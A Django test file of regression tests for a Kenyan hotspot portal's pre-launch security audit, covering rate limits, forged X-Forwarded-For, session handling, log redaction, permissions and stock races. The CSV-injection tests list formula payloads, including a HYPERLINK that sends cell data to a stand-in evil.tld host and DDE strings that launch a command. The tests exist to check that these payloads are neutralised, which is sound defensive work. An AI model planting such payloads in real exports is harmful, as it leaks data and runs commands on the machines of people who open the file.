"""Regression tests for the pre-launch security fixes.

Every test here corresponds to a specific finding from the pre-launch audit.
Where a fix changes behaviour deliberately (the recover flow no longer discloses
part of a code, for example) the test asserts the new, intended behaviour and
says why, so a future change that reintroduces the leak fails loudly.
"""

from decimal import Decimal
from unittest.mock import patch

from django.contrib.auth.models import Group, Permission, User
from django.core.cache import cache
from django.core.exceptions import ValidationError
from django.db import IntegrityError, transaction
from django.conf import settings
from django.test import TestCase, override_settings
from django.utils import timezone
from django.urls import reverse

from billing import services as billing_services
from billing.models import Invoice, InvoiceItem
from billing.reports import _csv_safe, report_csv, sales_report
from core import middleware as core_middleware
from core.middleware import redacted_path
from core.net import client_ip
from portal import services as portal_services
from vouchers.models import Voucher

from .helpers import (
    at_nairobi,
    days_ago,
    make_customer,
    make_package,
    make_payment,
    make_product,
    make_staff,
)


# ---------------------------------------------------------------------------
# CRITICAL: the portal purchase page had no rate limit at all
# ---------------------------------------------------------------------------
class PurchaseRateLimitTests(TestCase):
    """`start_payment` is unauthenticated and fires a real STK push.

    The JSON API was throttled; this view called `initiate_payment` directly and
    inherited nothing, so anyone could drive Daraja quota and send unsolicited
    M-Pesa prompts to arbitrary handset numbers.
    """

    def setUp(self):
        cache.clear()
        self.package = make_package(price="50.00")
        self.url = reverse("portal:start-payment", kwargs={"package_id": self.package.pk})

    def tearDown(self):
        cache.clear()

    def post(self, phone="0712345678"):
        return self.client.post(self.url, {"phone": phone})

    def test_repeated_purchases_are_throttled(self):
        with patch("portal.views.initiate_payment") as initiate:
            initiate.side_effect = lambda **kw: make_payment(amount="50.00")
            codes = [self.post().status_code for _ in range(15)]
        self.assertIn(429, codes, "the portal purchase page must throttle")
        self.assertLessEqual(initiate.call_count, 5)

    def test_a_different_number_does_not_reset_the_ip_limit(self):
        """Each request names a fresh number, so only the IP bucket can stop it."""
        limit = __import__("django.conf", fromlist=["settings"]).settings \
            .PURCHASE_RATE_LIMIT_PER_IP
        with patch("portal.views.initiate_payment") as initiate:
            initiate.side_effect = lambda **kw: make_payment(amount="50.00")
            codes = [
                self.post(phone=f"0712{n:06d}").status_code
                for n in range(limit + 6)
            ]
        self.assertEqual(
            initiate.call_count, limit,
            "the per-IP limit must hold even when every request names a new number",
        )
        self.assertIn(429, codes)

    def test_the_per_ip_limit_is_sized_for_a_whole_shop_not_one_customer(self):
        """The regression this limit's default exists for.

        Every customer on one hotspot reaches the portal through the site's own
        NAT, so `client_ip()` is the same for all of them. The old default of 10
        per IP per minute therefore rejected the eleventh purchase at the shop,
        for a customer who had bought once and done nothing wrong.

        50 distinct phones, one purchase each, one shared address: all must go
        through.
        """
        limit = settings.PURCHASE_RATE_LIMIT_PER_IP
        self.assertGreaterEqual(
            limit, 100,
            "the per-IP limit must leave room for ~100 customers sharing one NAT",
        )
        with patch("portal.views.initiate_payment") as initiate:
            initiate.side_effect = lambda **kw: make_payment(amount="50.00")
            codes = [
                self.post(phone=f"0712{n:06d}").status_code for n in range(50)
            ]
        self.assertEqual(
            initiate.call_count, 50,
            "50 customers behind one IP must all be able to buy",
        )
        self.assertNotIn(429, codes)

    def test_one_phone_hammering_is_still_blocked(self):
        """The per-phone limit is the real protection and must not be relaxed."""
        from django.test import override_settings as _override

        with patch("portal.views.initiate_payment") as initiate:
            initiate.side_effect = lambda **kw: make_payment(amount="50.00")
            with _override(PURCHASE_RATE_LIMIT_PER_IP=200):
                codes = [self.post(phone="0712345678").status_code for _ in range(12)]
        self.assertIn(429, codes)
        self.assertLessEqual(
            initiate.call_count,
            settings.PURCHASE_RATE_LIMIT_PER_PHONE + 1,
            "the per-phone limit must still stop one customer hammering, "
            "however generous the per-IP limit is",
        )

    def test_the_same_number_in_four_spellings_shares_one_bucket(self):
        """The phone limit must key on the normalised MSISDN."""
        with patch("portal.views.initiate_payment") as initiate:
            initiate.side_effect = lambda **kw: make_payment(amount="50.00")
            spellings = [
                "0712345678", "+254 712 345678", "254712345678", "0712-345-678",
            ]
            for i in range(12):
                self.post(phone=spellings[i % len(spellings)])
        self.assertLessEqual(
            initiate.call_count, 4,
            "one MSISDN spelled four ways must not get four separate buckets",
        )

    def test_a_normal_purchase_still_works(self):
        with patch("portal.views.initiate_payment") as initiate:
            payment = make_payment(amount="50.00")
            initiate.return_value = payment
            response = self.post()
        self.assertEqual(response.status_code, 302)
        self.assertEqual(initiate.call_count, 1)


# ---------------------------------------------------------------------------
# HIGH: X-Forwarded-For was trusted unconditionally
# ---------------------------------------------------------------------------
class ClientIpTests(TestCase):
    """Every IP-keyed rate limit derives its address from `client_ip`.

    Trusting XFF unconditionally meant one forged header gave every request a
    fresh bucket, defeating the login lockout, the receipt lockout and the
    payment limits.
    """

    @staticmethod
    def request(remote_addr="10.0.0.9", forwarded=None):
        from django.test import RequestFactory

        request = RequestFactory().post("/x/")
        request.META["REMOTE_ADDR"] = remote_addr
        if forwarded is not None:
            request.META["HTTP_X_FORWARDED_FOR"] = forwarded
        return request

    def test_xff_is_ignored_when_no_proxy_is_configured(self):
        # The shipped compose stack publishes gunicorn directly: there is no
        # proxy, so the header is whatever the caller typed.
        with override_settings(TRUSTED_PROXY_IPS=[]):
            self.assertEqual(client_ip(self.request(forwarded="1.2.3.4")), "10.0.0.9")

    def test_a_forged_xff_cannot_rotate_a_rate_limit_bucket(self):
        with override_settings(TRUSTED_PROXY_IPS=[]):
            keys = {
                client_ip(self.request(forwarded=f"10.0.0.{i}"))
                for i in range(20)
            }
        self.assertEqual(keys, {"10.0.0.9"}, "forged XFF must not create new buckets")

    @override_settings(TRUSTED_PROXY_IPS=["172.18.0.1"])
    def test_xff_is_honoured_from_a_trusted_proxy(self):
        request = self.request(remote_addr="172.18.0.1", forwarded="203.0.113.9, 172.18.0.1")
        self.assertEqual(client_ip(request), "203.0.113.9")

    @override_settings(TRUSTED_PROXY_IPS=["172.18.0.1"])
    def test_xff_from_an_untrusted_peer_is_ignored(self):
        request = self.request(remote_addr="198.51.100.7", forwarded="203.0.113.9")
        self.assertEqual(client_ip(request), "198.51.100.7")

    @override_settings(TRUSTED_PROXY_IPS=["not-an-ip", "172.18.0.1"])
    def test_a_typo_in_the_trusted_list_does_not_break_resolution(self):
        request = self.request(remote_addr="172.18.0.1", forwarded="203.0.113.9")
        self.assertEqual(client_ip(request), "203.0.113.9")

    def test_missing_remote_addr_is_handled(self):
        from django.test import RequestFactory

        request = RequestFactory().post("/x/")
        request.META.pop("REMOTE_ADDR", None)
        self.assertEqual(client_ip(request), "unknown")


# ---------------------------------------------------------------------------
# HIGH: portal sessions were neither cycled on login nor flushed on logout
# ---------------------------------------------------------------------------
class PortalSessionTests(TestCase):
    def setUp(self):
        cache.clear()
        self.customer = make_customer(phone="254712345678")
        self.package = make_package()
        self.voucher = self._voucher()

    def tearDown(self):
        cache.clear()

    def _voucher(self):
        voucher = Voucher.objects.create(package=self.package)
        voucher.status = Voucher.Status.ACTIVE
        voucher.customer = self.customer
        voucher.save()
        return voucher

    def _voucher_for(self, customer):
        voucher = Voucher.objects.create(package=self.package)
        voucher.status = Voucher.Status.UNUSED
        voucher.save()
        return voucher

    def _sign_in(self):
        return self.client.post(
            reverse("portal:login"),
            {"phone": self.customer.phone, "code": self.voucher.code},
        )

    def test_signing_in_issues_a_new_session_id(self):
        self.client.get(reverse("portal:packages"))
        before = self.client.session.session_key
        self._sign_in()
        after = self.client.session.session_key
        self.assertTrue(before and after)
        self.assertNotEqual(
            before, after,
            "the session id must be cycled on sign-in or a planted id is inherited",
        )

    def test_logout_discards_the_payment_token(self):
        """Popping only the identity keys left a paid voucher code readable.

        On a shared or kiosk machine the next person could read /pay/status/ and
        see the previous customer's code.
        """
        self._sign_in()
        payment = make_payment(customer=self.customer, package=self.package)
        session = self.client.session
        session["portal_payment_token"] = payment.public_token
        session.save()

        self.client.post(reverse("portal:logout"))
        self.assertNotIn(
            "portal_payment_token", self.client.session,
            "logout must discard the whole session, not just the identity keys",
        )

    def test_redeeming_also_cycles_the_session_id(self):
        other = make_customer(phone="254799999999")
        code = self._voucher_for(other)
        self.client.get(reverse("portal:redeem"))
        before = self.client.session.session_key
        self.client.post(
            reverse("portal:redeem"),
            {"phone": other.phone, "code": code.code},
        )
        self.assertNotEqual(self.client.session.session_key, before)


# ---------------------------------------------------------------------------
# HIGH: /redeem/ was an unthrottled oracle over a bearer token
# ---------------------------------------------------------------------------
class RedeemRateLimitTests(TestCase):
    def setUp(self):
        cache.clear()
        self.customer = make_customer(phone="254712345678")

    def tearDown(self):
        cache.clear()

    def test_brute_forcing_codes_is_throttled(self):
        codes = [
            self.client.post(
                reverse("portal:redeem"),
                {"phone": self.customer.phone, "code": f"AAAA{i:04d}"},
            ).status_code
            for i in range(15)
        ]
        self.assertIn(429, codes)

    def test_the_redeem_scope_does_not_burn_the_sign_in_lockout(self):
        """Redeeming guesses must not lock the victim out of signing in."""
        for i in range(6):
            self.client.post(
                reverse("portal:redeem"),
                {"phone": self.customer.phone, "code": f"ZZZZ{i:04d}"},
            )
        self.assertFalse(
            portal_services.login_locked_out("phone", self.customer.phone),
            "redeem must use its own scope so it cannot DoS the sign-in lockout",
        )
        self.assertTrue(portal_services.login_locked_out("redeem-phone", self.customer.phone))


# ---------------------------------------------------------------------------
# HIGH: the M-Pesa callback secret and status token reached the access log
# ---------------------------------------------------------------------------
class LogRedactionTests(TestCase):
    class FakeRequest:
        def __init__(self, full_path):
            self._full_path = full_path

        def get_full_path(self):
            return self._full_path

    def test_the_callback_secret_is_not_in_the_logged_path(self):
        request = self.FakeRequest("/api/pay/cb/sup3r-s3cret-value/")
        redacted = redacted_path(request)
        self.assertNotIn("sup3r-s3cret-value", redacted)
        self.assertIn("/api/pay/cb/***/", redacted)

    def test_the_redacted_prefix_is_the_live_route(self):
        """The redactor and the URL conf must agree, or redaction silently stops.

        If the route is renamed and only urls.py changes, this redactor keeps
        matching the old prefix and every callback is logged with its live secret
        in it. The symptom is a secret in the log file, not a test failure, so
        the agreement is asserted rather than assumed.
        """
        from django.urls import resolve, reverse

        from payments.daraja import CALLBACK_PATH_PREFIX

        self.assertEqual(reverse("payments:mpesa-callback", args=["s3cret"]), "/api/pay/cb/s3cret/")

        resolved = resolve("/api/pay/cb/s3cret/")
        self.assertEqual(resolved.kwargs["secret"], "s3cret")
        # And the old path is gone entirely, not merely unused.
        from django.urls import Resolver404

        with self.assertRaises(Resolver404):
            resolve("/api/mpesa/callback/s3cret/")

        # The redactor's pattern is built from the same constant.
        self.assertIn(CALLBACK_PATH_PREFIX, core_middleware._CALLBACK_SECRET_RE.pattern)

    def test_no_public_url_names_the_payment_provider(self):
        """The callback path must not advertise the rail.

        Swept over every registered URL pattern, because the point is that the
        name is absent from the *public surface*, and one hand-edited pattern
        elsewhere would otherwise reintroduce it.
        """
        from django.urls import get_resolver

        def walk(resolver, prefix=""):
            for entry in resolver.url_patterns:
                if hasattr(entry, "url_patterns"):
                    yield from walk(entry, prefix + str(entry.pattern))
                else:
                    yield prefix + str(entry.pattern)

        suspicious = ("mpesa", "safaricom", "daraja", "stk")
        for pattern in walk(get_resolver()):
            lowered = pattern.lower()
            for word in suspicious:
                self.assertNotIn(
                    word, lowered,
                    f"public URL pattern {pattern!r} names the payment provider",
                )

    def test_the_status_token_is_not_in_the_logged_path(self):
        request = self.FakeRequest("/api/payments/42/status/?token=abc123XYZ")
        redacted = redacted_path(request)
        self.assertNotIn("abc123XYZ", redacted)
        self.assertIn("token=***", redacted)

    def test_ordinary_paths_are_untouched(self):
        request = self.FakeRequest("/billing/invoices/?q=router")
        self.assertEqual(redacted_path(request), "/billing/invoices/?q=router")

    def test_gunicorn_is_not_asked_to_log_the_path(self):
        """The real control: gunicorn's format must omit %r, %U and %q."""
        from pathlib import Path

        entrypoint = Path(__file__).resolve().parents[2] / "entrypoint.sh"
        text = entrypoint.read_text(encoding="utf-8")
        format_line = next(
            line for line in text.splitlines() if "access-logformat" in line
        )
        for atom in ("%r", "%U", "%q"):
            self.assertNotIn(
                atom, format_line,
                f"{atom} in the gunicorn access log format would log the callback secret",
            )


# ---------------------------------------------------------------------------
# HIGH: voucher codes are bearer tokens and must not be logged
# ---------------------------------------------------------------------------
class VoucherCodeLoggingTests(TestCase):
    def test_a_successful_payment_does_not_log_the_voucher_code(self):
        from payments.services import _settle_success

        customer = make_customer(phone="254712345678")
        package = make_package()
        payment = make_payment(customer=customer, package=package, amount="50.00")

        with self.assertLogs("payments.services", level="DEBUG") as captured:
            _settle_success(
                payment,
                {"Amount": "50.00", "MpesaReceiptNumber": "RCP123456"},
            )

        issued = Voucher.objects.get(pk=payment.voucher_id)
        joined = "\n".join(captured.output)
        self.assertNotIn(
            issued.code, joined,
            "a voucher code is a bearer token for paid bandwidth and must never "
            "be written to a log file",
        )
        self.assertIn(
            str(issued.pk), joined,
            "the log must stay useful: identify the voucher by id, not by code",
        )


# ---------------------------------------------------------------------------
# HIGH: any staff member could mint redeemable vouchers from the admin
# ---------------------------------------------------------------------------
class VoucherGenerationPermissionTests(TestCase):
    """`generate/` sat behind `admin_view()`, which only checks `is_staff`.

    A Cashier could create 5000 UNUSED codes per request, and redeeming one is
    free, so that was unmetered bandwidth sold for nothing.
    """

    def setUp(self):
        self.url = reverse("admin:vouchers_voucher_generate")
        self.package = make_package()
        Group.objects.get_or_create(name="Cashier")
        Group.objects.get_or_create(name="Manager")

    def test_a_cashier_cannot_reach_the_generation_page(self):
        cashier = make_staff(groups=["Cashier"])
        self.client.force_login(cashier)
        response = self.client.get(self.url)
        self.assertEqual(response.status_code, 403)
        self.assertEqual(Voucher.objects.count(), 0)

    def test_a_cashier_cannot_post_a_batch(self):
        cashier = make_staff(groups=["Cashier"])
        self.client.force_login(cashier)
        response = self.client.post(
            self.url, {"package": self.package.pk, "quantity": 10, "valid_for_days": 0}
        )
        self.assertEqual(response.status_code, 403)
        self.assertEqual(Voucher.objects.count(), 0, "no codes may be created")

    def test_a_staff_member_with_the_permission_may_generate(self):
        user = make_staff()
        user.user_permissions.add(
            Permission.objects.get(codename="add_voucher")
        )
        user = User.objects.get(pk=user.pk)  # drop the perm cache
        self.client.force_login(user)
        response = self.client.post(
            self.url, {"package": self.package.pk, "quantity": 3, "valid_for_days": 0}
        )
        self.assertEqual(response.status_code, 302)
        self.assertEqual(Voucher.objects.count(), 3)

    def test_a_superuser_may_generate(self):
        root = make_staff(superuser=True)
        self.client.force_login(root)
        response = self.client.post(
            self.url, {"package": self.package.pk, "quantity": 2, "valid_for_days": 0}
        )
        self.assertEqual(response.status_code, 302)
        self.assertEqual(Voucher.objects.count(), 2)


# ---------------------------------------------------------------------------
# HIGH: stock was moved per line, not per product
# ---------------------------------------------------------------------------
class StockAggregationTests(TestCase):
    """Two lines for one product each wrote the same decremented value.

    `select_related()` builds one Python instance per row, not per related row,
    so both lines read the same pre-loop `stock_qty` and the second write
    overwrote the first: two routers left the shop and stock read one lower.
    """

    def setUp(self):
        self.product = make_product(
            price="100.00", track_stock=True, stock_qty=5
        )

    def test_two_lines_for_one_product_decrement_by_the_sum(self):
        invoice = billing_services.create_invoice(lines=[
            {"product": self.product, "qty": 2, "unit_price": "100.00"},
            {"product": self.product, "qty": 1, "unit_price": "100.00"},
        ])
        billing_services.issue_invoice(invoice)
        self.product.refresh_from_db()
        self.assertEqual(
            self.product.stock_qty, 2,
            "3 units sold from a stock of 5 must leave 2, not 4",
        )

    def test_the_stock_check_aggregates_across_lines(self):
        """Five single-unit lines against a stock of 4 must be refused."""
        product = make_product(price="10.00", track_stock=True, stock_qty=4)
        invoice = billing_services.create_invoice(lines=[
            {"product": product, "qty": 1, "unit_price": "10.00"} for _ in range(5)
        ])
        with self.assertRaises(billing_services.InsufficientStock):
            billing_services.issue_invoice(invoice)
        product.refresh_from_db()
        self.assertEqual(product.stock_qty, 4, "a refused issue must not move stock")

    def test_five_lines_against_a_stock_of_five_is_allowed(self):
        """The boundary is exact stock, not one short of it."""
        product = make_product(price="10.00", track_stock=True, stock_qty=5)
        invoice = billing_services.create_invoice(lines=[
            {"product": product, "qty": 1, "unit_price": "10.00"} for _ in range(5)
        ])
        billing_services.issue_invoice(invoice)
        product.refresh_from_db()
        self.assertEqual(product.stock_qty, 0)

    def test_voiding_a_multi_line_invoice_restores_the_sum(self):
        invoice = billing_services.create_invoice(lines=[
            {"product": self.product, "qty": 2, "unit_price": "100.00"},
            {"product": self.product, "qty": 1, "unit_price": "100.00"},
        ])
        billing_services.issue_invoice(invoice)
        self.product.refresh_from_db()
        self.assertEqual(self.product.stock_qty, 2)

        billing_services.void_invoice(invoice, reason="customer changed mind")
        self.product.refresh_from_db()
        self.assertEqual(
            self.product.stock_qty, 5,
            "voiding must give back all 3 units, not 1",
        )

    def test_the_conditional_update_refuses_to_oversell(self):
        """The DB-level guard: `WHERE stock_qty >= qty`."""
        product = make_product(price="10.00", track_stock=True, stock_qty=1)
        invoice = billing_services.create_invoice(lines=[
            {"product": product, "qty": 1, "unit_price": "10.00"},
            {"product": product, "qty": 1, "unit_price": "10.00"},
        ])
        with self.assertRaises(billing_services.InsufficientStock):
            billing_services.issue_invoice(invoice)
        product.refresh_from_db()
        self.assertEqual(product.stock_qty, 1)


# ---------------------------------------------------------------------------
# HIGH: negative prices and quantities were accepted
# ---------------------------------------------------------------------------
class NegativeValueTests(TestCase):
    def setUp(self):
        self.product = make_product(price="100.00", track_stock=True, stock_qty=10)

    def test_the_model_validator_rejects_a_negative_price(self):
        item = InvoiceItem(
            invoice=Invoice.objects.create(number="INV-2026-999999"),
            description="x", qty=1, unit_price=Decimal("-100.00"),
        )
        with self.assertRaises(ValidationError):
            item.full_clean()

    def test_the_form_rejects_a_negative_price(self):
        from billing.forms import InvoiceItemForm

        form = InvoiceItemForm({
            "product": self.product.pk, "description": "x", "qty": 1,
            "unit_price": "-100.00",
        })
        self.assertFalse(form.is_valid())
        self.assertIn("unit_price", form.errors)

    def test_the_service_rejects_a_negative_price(self):
        """`objects.create()` runs no validators, so the service must guard."""
        with self.assertRaises(billing_services.BillingError):
            billing_services.create_invoice(lines=[
                {"product": self.product, "qty": 1, "unit_price": "-100.00"},
            ])

    def test_the_service_rejects_a_negative_quantity(self):
        """A negative qty credited stock back on issue."""
        with self.assertRaises(billing_services.BillingError):
            billing_services.create_invoice(lines=[
                {"product": self.product, "qty": -2, "unit_price": "100.00"},
            ])

    def test_a_zero_quantity_is_rejected(self):
        with self.assertRaises(billing_services.BillingError):
            billing_services.create_invoice(lines=[
                {"product": self.product, "qty": 0, "unit_price": "100.00"},
            ])

    def test_the_database_rejects_a_negative_price(self):
        """Belt and braces: a CHECK constraint the application cannot bypass."""
        invoice = Invoice.objects.create(number="INV-2026-999998")
        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                InvoiceItem.objects.create(
                    invoice=invoice, description="x", qty=1,
                    unit_price=Decimal("-1.00"),
                )

    def test_a_zero_price_line_is_allowed(self):
        """A giveaway line is legitimate; only *negative* money is not."""
        invoice = billing_services.create_invoice(lines=[
            {"product": self.product, "qty": 1, "unit_price": "0.00"},
        ])
        self.assertEqual(invoice.items.get().unit_price, Decimal("0.00"))


# ---------------------------------------------------------------------------
# HIGH: mark_paid trusted the caller's stale copy of the invoice
# ---------------------------------------------------------------------------
class MarkPaidRaceTests(TestCase):
    def test_a_voided_invoice_cannot_be_marked_paid_from_a_stale_object(self):
        """A manager's void racing a cashier's "mark paid" left it reading paid.

        The void restored the stock and committed, then mark_paid's UPDATE
        stamped status=paid on the same row, so a refunded invoice reported as
        revenue and printed as a receipt.
        """
        invoice = billing_services.create_invoice(lines=[
            {"product": make_product(price="10.00"), "qty": 1, "unit_price": "10.00"},
        ])
        billing_services.issue_invoice(invoice)

        stale = Invoice.objects.get(pk=invoice.pk)  # the caller's copy
        billing_services.void_invoice(invoice, reason="duplicate charge")

        with self.assertRaises(billing_services.InvalidTransition):
            billing_services.mark_paid(stale)

        invoice.refresh_from_db()
        self.assertEqual(invoice.status, Invoice.Status.VOID)

    def test_marking_paid_twice_is_refused(self):
        invoice = billing_services.create_invoice(lines=[
            {"product": make_product(price="10.00"), "qty": 1, "unit_price": "10.00"},
        ])
        billing_services.issue_invoice(invoice)
        billing_services.mark_paid(invoice)
        with self.assertRaises(billing_services.InvalidTransition):
            billing_services.mark_paid(invoice)


# ---------------------------------------------------------------------------
# HIGH: CSV formula injection in the sales report
# ---------------------------------------------------------------------------
class CsvInjectionTests(TestCase):
    """A cashier plants the payload; a *manager* opens the export and it fires.

    That crosses a privilege boundary, which is what makes it worth fixing at
    the writer rather than trusting the description field.
    """

    PAYLOADS = [
        '=HYPERLINK("http://evil.tld/?d="&A1,"click")',
        "+cmd|' /C calc'!A0",
        "-1+1+cmd|' /C calc'!A0",
        '@SUM(1+1)*cmd|\' /C calc\'!A0',
        "  =1+1",
        "\t=1+1",
    ]

    def test_every_formula_payload_is_neutralised(self):
        for payload in self.PAYLOADS:
            with self.subTest(payload=payload):
                self.assertTrue(_csv_safe(payload).startswith("'"))
                self.assertNotEqual(_csv_safe(payload), payload)

    def test_ordinary_text_is_untouched(self):
        for value in ["Router", "Cat5 cable", "5-core", "", "2 switches"]:
            self.assertEqual(_csv_safe(value), value)

    def test_numbers_and_none_keep_their_type(self):
        self.assertEqual(_csv_safe(5), 5)
        self.assertEqual(_csv_safe(Decimal("1500.00")), Decimal("1500.00"))
        self.assertIsNone(_csv_safe(None))

    def test_a_negative_number_is_not_mangled_into_text(self):
        """`-50.00` is read by a spreadsheet as a number, not a formula."""
        self.assertEqual(_csv_safe("-50.00"), "-50.00")

    def test_a_planted_description_is_neutralised_in_the_export(self):
        payload = '=HYPERLINK("http://evil.tld","x")'
        product = make_product(name=payload, price="10.00")
        issued_at = at_nairobi(
            timezone.localdate().year, timezone.localdate().month,
            timezone.localdate().day, 9,
        )
        invoice = billing_services.create_invoice(
            customer_name="Walk-in",
            lines=[{"product": product, "qty": 1, "unit_price": "10.00"}],
            now=issued_at,
        )
        billing_services.issue_invoice(invoice, now=issued_at)
        billing_services.mark_paid(invoice, now=issued_at)

        rows = report_csv(sales_report(start=days_ago(1), end=days_ago(0)))
        flat = [cell for row in rows for cell in row]
        self.assertIn("'", "".join(str(c) for c in flat))
        self.assertNotIn(payload, flat, "the raw payload must not reach the CSV")
        self.assertIn("'" + payload, flat)


# ---------------------------------------------------------------------------
# Settings hardening
# ---------------------------------------------------------------------------
class SettingsHardeningTests(TestCase):
    def test_an_empty_bool_falls_back_to_the_default(self):
        """`DJANGO_SECURE_COOKIES=` is how `.env.example` ships the key.

        Treating that empty string as False silently switched off Secure cookies,
        HSTS and SECURE_PROXY_SSL_HEADER while the file's comment promised the
        opposite.
        """
        import importlib
        import os

        from hotspot import settings as settings_module

        original = os.environ.get("DJANGO_SECURE_COOKIES")
        try:
            os.environ["DJANGO_DEBUG"] = "False"
            os.environ["DJANGO_SECURE_COOKIES"] = ""
            reloaded = importlib.reload(settings_module)
            self.assertTrue(
                reloaded.SECURE_COOKIES,
                "an empty value must mean 'derive from DEBUG', not False",
            )
            self.assertEqual(reloaded.SESSION_COOKIE_SECURE, True)
            self.assertEqual(reloaded.SECURE_HSTS_SECONDS, 31536000)

            os.environ["DJANGO_SECURE_COOKIES"] = "0"
            reloaded = importlib.reload(settings_module)
            self.assertFalse(reloaded.SECURE_COOKIES, "an explicit 0 must still win")

            os.environ["DJANGO_SECURE_COOKIES"] = "  "
            reloaded = importlib.reload(settings_module)
            self.assertTrue(reloaded.SECURE_COOKIES, "whitespace is still empty")
        finally:
            for key in ("DJANGO_DEBUG", "DJANGO_SECURE_COOKIES"):
                if key in os.environ:
                    del os.environ[key]
            if original is not None:
                os.environ["DJANGO_SECURE_COOKIES"] = original
            importlib.reload(settings_module)